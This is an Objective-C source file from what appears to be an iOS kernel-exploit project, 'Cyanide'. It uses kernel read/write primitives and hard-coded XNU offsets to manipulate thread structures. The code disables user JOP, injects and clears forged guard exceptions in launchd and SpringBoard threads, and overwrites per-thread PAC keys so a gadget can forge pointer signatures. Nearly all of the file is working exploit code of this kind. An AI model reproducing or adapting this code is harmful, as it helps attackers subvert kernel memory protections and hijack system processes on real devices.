//
//  Thread.m
//  Cyanide
//
//  Created by seo on 4/4/26.
//

#import "Thread.h"

#import <Foundation/Foundation.h>
#import "../kexploit/kutils.h"
#import "../kexploit/offsets.h"
#import "../kexploit/krw.h"
#import "../kexploit/ksafe.h"
#import "../kexploit/kexploit_opa334.h"
#import "../kexploit/kernel_backend.h"
#import "../kexploit/terminus/krw/terminus_krw.h"

// xnu-10002.81.5/osfmk/kern/ast.h
#define AST_GUARD               0x1000

// xnu-10002.81.5/osfmk/kern/thread.h
#define TH_IN_MACH_EXCEPTION    0x8000          /* Thread is currently handling a mach exception */

// xnu-11417.140.69/bsd/sys/reason.h
#define OS_REASON_GUARD         23
#define KRW27_THREAD_MACHINE_FLAGS 0x100U
#define KRW27_THREAD_OPTIONS       0xc8U
#define KRW27_DISABLE_USER_JOP     0x1U
#define KRW27_TH_IN_MACH_EXCEPTION 0x8000U

// A raw pointer range is not proof a thread slot is still live: launchd /
// SpringBoard threads churn and their zone slots can be freed or reused.
// Verify the thread->tro link and tro->owner backlink (and, when available,
// the kernel_map snapshot) before any live-field write.
static bool cy_thread_slot_live(uint64_t thread)
{
    if (!is_kaddr_valid(thread)) return false;
    if (ksafe_available() && !kaddr_is_mapped(thread, 0x430)) {
        (void)ksafe_refresh();   // snapshot may predate this thread's allocation
        if (!kaddr_is_mapped(thread, 0x430)) return false;
    }
    uint64_t tro = kread_ptr(thread + off_thread_t_tro);
    if (!is_kaddr_valid(tro)) return false;
    if (ksafe_available() && !kaddr_is_mapped(tro, 8)) {
        (void)ksafe_refresh();
        if (!kaddr_is_mapped(tro, 8)) return false;
    }
    if (kread_ptr(tro) != thread) return false;
    return true;
}

bool thread_disable_user_jop(uint64_t thread)
{
    if (!cy_kernel_is_terminus()) return true;
    if (!cy_thread_slot_live(thread)) return false;
    uint64_t q = kread64(thread + KRW27_THREAD_MACHINE_FLAGS);
    uint32_t flags = (uint32_t)q;
    if (flags & KRW27_DISABLE_USER_JOP) return true;
    uint64_t desired = (1ULL << 32) |
        (uint64_t)(flags | KRW27_DISABLE_USER_JOP);
    if (!krw_is_ready() || krw_kmax64(thread + KRW27_THREAD_MACHINE_FLAGS,
                                      desired) != KRWStatusOK)
        return false;
    uint64_t q2 = kread64(thread + KRW27_THREAD_MACHINE_FLAGS);
    return ((uint32_t)q2 & KRW27_DISABLE_USER_JOP) != 0;
}

bool thread_clear_in_mach_exception(uint64_t thread)
{
    if (!cy_kernel_is_terminus()) return true;
    if (!cy_thread_slot_live(thread)) return false;
    uint64_t q = kread64(thread + KRW27_THREAD_OPTIONS);
    if (!(q & KRW27_TH_IN_MACH_EXCEPTION)) return true;
    // Terminus's H12/H18 zero graph can republish residue on a bare zero;
    // zero the qword through the active bulk-authoritative write route, then
    // restore the low 16 option bits through the max carrier with a nonzero
    // high padding lane (verified 24A446 installer path). Only bit 15 is
    // required to be clear.
    uint32_t options = (uint32_t)q & 0xffffU & ~KRW27_TH_IN_MACH_EXCEPTION;
    if (!krw_is_ready()) return false;
    kwrite64(thread + KRW27_THREAD_OPTIONS, 0);
    if (kread64(thread + KRW27_THREAD_OPTIONS) & KRW27_TH_IN_MACH_EXCEPTION)
        return false;
    uint64_t desired = (1ULL << 32) | (uint64_t)options;
    (void)krw_kmax64(thread + KRW27_THREAD_OPTIONS, desired);
    uint64_t q2 = kread64(thread + KRW27_THREAD_OPTIONS);
    return (q2 & KRW27_TH_IN_MACH_EXCEPTION) == 0;
}

bool inject_guard_exception(uint64_t thread, uint64_t code)
{
    if (!is_kaddr_valid(thread_get_t_tro(thread)))
    {
        printf("[%s:%d] got invalid tro of thread, not injecting exception since thread is dead", __FUNCTION__, __LINE__);
        return false;
    }
    if (cy_kernel_is_terminus()) {
        if (!thread_disable_user_jop(thread)) {
            printf("[%s:%d] failed to disable user JOP on thread %#llx\n",
                   __FUNCTION__, __LINE__, thread);
            return false;
        }
        // Verified 24A446 Terminus guard arm: os_reason/type as one qword
        // (high plane nonzero), code + zero subcode, then AST via an atomic
        // high-half max on the qword below ast, and kick the active CPU.
        // Do NOT require an AST read-back: the target can consume the AST and
        // clear the bit before the slow carrier read completes. The earlier
        // rollback-on-readback race could undo guard metadata after delivery.
        uint64_t osType = ((uint64_t)12ULL << 32) | (uint64_t)OS_REASON_GUARD;
        kwrite64(thread + off_thread_mach_exc_info_os_reason, osType);
        kwrite64(thread + off_thread_mach_exc_info_code, code);
        kwrite64(thread + off_thread_mach_exc_info_code + 8, 0);
        uint64_t astQ = kread64(thread + off_thread_ast - 4);
        uint64_t astNq = astQ | ((uint64_t)AST_GUARD << 32);
        (void)krw_kmax64(thread + off_thread_ast - 4, astNq);
        uint64_t cpuData = kread_ptr(thread + 0x1b8);
        if (is_kaddr_valid(cpuData) && kread64(cpuData + 0x30) == thread) {
            uint64_t pendQ = kread64(cpuData + 0x4c - 4);
            uint64_t pendNq = pendQ | ((uint64_t)AST_GUARD << 32);
            (void)krw_kmax64(cpuData + 0x4c - 4, pendNq);
        }
        return true;
    }

    // All-or-nothing (round 8): launchd threads churn, and a thread freed
    // BETWEEN the caller's validation and these writes takes the writes into a
    // freed threads-zone element (panic-full-2026-09-29-215904). Snapshot the
    // pre-write state, write, then VERIFY every field — on any mismatch,
    // restore the pre-write values and report failure loudly, so a partial
    // arm can never persist.
    if(SYSTEM_VERSION_GREATER_THAN_OR_EQUAL_TO(@"18.4")) {
        uint32_t oldReason = kread32(thread + off_thread_mach_exc_info_os_reason);
        uint32_t oldType   = kread32(thread + off_thread_mach_exc_info_exception_type);
        uint64_t oldCode   = kread64(thread + off_thread_mach_exc_info_code);
        uint32_t oldAst    = kread32(thread + off_thread_ast);

        const uint32_t guardType = 0U;
        kwrite32(thread + off_thread_mach_exc_info_os_reason, OS_REASON_GUARD);
        kwrite32(thread + off_thread_mach_exc_info_exception_type, guardType);
        kwrite64(thread + off_thread_mach_exc_info_code, code);
        kwrite32(thread + off_thread_ast, oldAst | AST_GUARD);

        if (kread32(thread + off_thread_mach_exc_info_os_reason) != OS_REASON_GUARD ||
            kread32(thread + off_thread_mach_exc_info_exception_type) != guardType ||
            kread64(thread + off_thread_mach_exc_info_code) != code ||
            !(kread32(thread + off_thread_ast) & AST_GUARD)) {
            printf("[%s:%d] PARTIAL-WRITE ROLLBACK on thread %#llx — verify "
                   "failed (thread freed mid-arm?); pre-write state restored\n",
                   __FUNCTION__, __LINE__, thread);
            kwrite32(thread + off_thread_mach_exc_info_os_reason, oldReason);
            kwrite32(thread + off_thread_mach_exc_info_exception_type, oldType);
            kwrite64(thread + off_thread_mach_exc_info_code, oldCode);
            kwrite32(thread + off_thread_ast, oldAst);
            return false;
        }
    } else {
        uint64_t oldCode = kread64(thread + off_thread_guard_exc_info_code);
        uint32_t oldAst  = kread32(thread + off_thread_ast);

        kwrite64(thread + off_thread_guard_exc_info_code, code);
        kwrite32(thread + off_thread_ast, oldAst | AST_GUARD);

        if (kread64(thread + off_thread_guard_exc_info_code) != code ||
            !(kread32(thread + off_thread_ast) & AST_GUARD)) {
            printf("[%s:%d] PARTIAL-WRITE ROLLBACK on thread %#llx — verify "
                   "failed (thread freed mid-arm?); pre-write state restored\n",
                   __FUNCTION__, __LINE__, thread);
            kwrite64(thread + off_thread_guard_exc_info_code, oldCode);
            kwrite32(thread + off_thread_ast, oldAst);
            return false;
        }
    }
    return true;
}

bool clear_guard_exception(uint64_t thread)
{
    // Round 16: validity + ownership gates. The un-arm runs on timeout/
    // abandon/stop — possibly seconds after arming — and launchd threads die
    // in between. The slot may be FREED (a kread on a trimmed zone page
    // faults the kernel synchronously — the copy_validate class) or REUSED by
    // another live thread (a kwrite then corrupts an object we do not own).
    // So: gate the reads, then gate the WRITE on the read-back proving this
    // slot still carries OUR arm. A live thread we armed keeps AST_GUARD set
    // until we clear it, so the ownership check never skips a real un-arm —
    // the 195243-class orphaned-guard contract is preserved.
    if (!is_kaddr_valid(thread)) {
        printf("[%s:%d] un-arm skipped: thread %#llx not a kernel pointer\n",
               __FUNCTION__, __LINE__, thread);
        return false;
    }
    uint32_t span = MAX(off_thread_ast + 4,
                    MAX(off_thread_mach_exc_info_code + 8,
                        off_thread_guard_exc_info_code + 8));
    // The ksafe map is a snapshot taken when it was brought up (e.g. by the
    // Process Viewer). A thread created after that -- like the SpringBoard
    // threads armed for a later File Browser unlock -- reads as "not mapped"
    // although it is live and armed; skipping its un-arm left the guard
    // pending, and SpringBoard died of that EXC_GUARD (INVALID_RIGHT) seconds
    // later (SpringBoard-2026-10-10-151450). A skipped un-arm of a live thread
    // is a certain crash, so refresh the snapshot and re-check before
    // skipping; only a thread still unmapped in a fresh snapshot is skipped.
    if (ksafe_available() && !kaddr_is_mapped(thread, span)) {
        (void)ksafe_refresh();   // rate-limited; a refresh just done counts too
        if (!kaddr_is_mapped(thread, span)) {
            printf("[%s:%d] un-arm skipped: thread %#llx outside the ksafe map "
                   "even after a refresh — no deref\n",
                   __FUNCTION__, __LINE__, thread);
            ksafe_describe(thread, span);
            return false;
        }
        printf("[%s:%d] thread %#llx mapped after a ksafe refresh — un-arming\n",
               __FUNCTION__, __LINE__, thread);
    }
    krw_op_error_clear();   // sticky/process-wide — reflect only THIS read
    uint32_t ast = kread32(thread + off_thread_ast);
    if (krw_op_error()) {
        // The read zero-filled: we cannot tell armed from reused. Writing on
        // unverifiable state risks corrupting a reused slot (and the write
        // would fail safe anyway while the sockets are down). Loud, because a
        // LIVE armed thread we could not un-arm is the 195243-class
        // detonator.
        printf("[%s:%d] UN-ARM UNVERIFIABLE on thread %#llx — ast read "
               "zero-filled (KRW op-error); NOT writing. If the thread is live "
               "and armed, its guard may orphan at teardown\n",
               __FUNCTION__, __LINE__, thread);
        return false;
    }
    if (!(ast & AST_GUARD)) {
        // Not armed: already cleared, the trap was already consumed, or the
        // slot was freed/reused — nothing of ours is there, and writing would
        // touch an object we do not own. Common path for threads that already
        // trapped.
        return true;
    }

    kwrite32(thread + off_thread_ast, ast & ~AST_GUARD);

    // Round 13: PROVE the un-arm landed. An orphaned AST_GUARD whose exc-info
    // points at a torn-down session's port is the 195243-class detonator
    // (exception to a dead port → launchd exits ~22 s later). The arm path
    // readback-verifies; the un-arm now does too, loudly.
    uint32_t astAfter = kread32(thread + off_thread_ast);
    bool cleared = !(astAfter & AST_GUARD);
    if (!cleared) {
        printf("[%s:%d] UN-ARM VERIFY FAILED on thread %#llx (ast=%#x still has "
               "AST_GUARD) — orphaned-guard risk if this session tears down\n",
               __FUNCTION__, __LINE__, thread, astAfter);
    }

    if(SYSTEM_VERSION_GREATER_THAN_OR_EQUAL_TO(@"18.4")) {
        const uint32_t guardType = cy_kernel_is_terminus() ? 12U : 0U;
        if(kread32(thread + off_thread_mach_exc_info_os_reason) == OS_REASON_GUARD && kread32(thread + off_thread_mach_exc_info_exception_type) == guardType) {
            kwrite32(thread + off_thread_mach_exc_info_os_reason, 0);
            kwrite32(thread + off_thread_mach_exc_info_exception_type, 0);
            kwrite64(thread + off_thread_mach_exc_info_code, 0);
            if (cy_kernel_is_terminus()) kwrite64(thread + off_thread_mach_exc_info_code + 8, 0);
        }
    } else {
        kwrite64(thread + off_thread_guard_exc_info_code, 0);
    }
    return cleared;
}

bool thread_get_state_wrapper(mach_port_t machThread, arm_thread_state64_internal *outState)
{
    mach_msg_type_number_t count = ARM_THREAD_STATE64_COUNT;
    kern_return_t kr = thread_get_state(machThread, ARM_THREAD_STATE64, (thread_state_t)outState, &count);
    if (kr != KERN_SUCCESS) {
        printf("[%s:%d] Unable to read thread state: 0x%x (%s)", __FUNCTION__, __LINE__, kr, mach_error_string(kr));
        return false;
    }
    return true;
}

bool thread_set_state_wrapper(mach_port_t machThread, uint64_t threadAddr, arm_thread_state64_internal *state)
{
    uint16_t options = 0;
    if (threadAddr) {
        options = thread_get_options(threadAddr);
        options |= TH_IN_MACH_EXCEPTION;
        thread_set_options(threadAddr, options);
    }

    kern_return_t kr = thread_set_state(machThread, ARM_THREAD_STATE64, (thread_state_t)state, ARM_THREAD_STATE64_COUNT);
    if (kr != KERN_SUCCESS) {
        printf("[%s:%d] Failed thread_set_state: 0x%x (%s)", __FUNCTION__, __LINE__, kr, mach_error_string(kr));
        return false;
    }

    if (threadAddr) {
        options &= ~TH_IN_MACH_EXCEPTION;
        thread_set_options(threadAddr, options);
    }
    return true;
}

bool thread_resume_wrapper(mach_port_t machThread)
{
    kern_return_t kr = thread_resume(machThread);
    if (kr != KERN_SUCCESS) {
        printf("[%s:%d] Unable to resume thread: 0x%x (%s)\n", __FUNCTION__, __LINE__, kr, mach_error_string(kr));
        return false;
    }
    return true;
}

// F-10: kwrite64 is fail-safe (a skipped write is silent), and a skipped key
// write means the gadget signs with the thread's PREVIOUS keys — a bad
// signature that would be replied into launchd/SpringBoard. Read both words
// back with the per-call checked read and require an exact match; false =
// do not use this thread to sign.
bool thread_set_pac_keys(uint64_t threadAddr, uint64_t keyA, uint64_t keyB)
{
    kwrite64(threadAddr + off_thread_machine_rop_pid, keyA);
    kwrite64(threadAddr + off_thread_machine_jop_pid, keyB);
    uint64_t gotA = 0, gotB = 0;
    if (!early_kread_checked(threadAddr + off_thread_machine_rop_pid, &gotA, sizeof(gotA)) ||
        !early_kread_checked(threadAddr + off_thread_machine_jop_pid, &gotB, sizeof(gotB))) {
        printf("[%s:%d] key read-back failed (thread 0x%llx)\n",
               __FUNCTION__, __LINE__, threadAddr);
        return false;
    }
    if (gotA != keyA || gotB != keyB) {
        printf("[%s:%d] key read-back mismatch (thread 0x%llx): A %s, B %s\n",
               __FUNCTION__, __LINE__, threadAddr,
               gotA == keyA ? "ok" : "MISMATCH", gotB == keyB ? "ok" : "MISMATCH");
        return false;
    }
    return true;
}
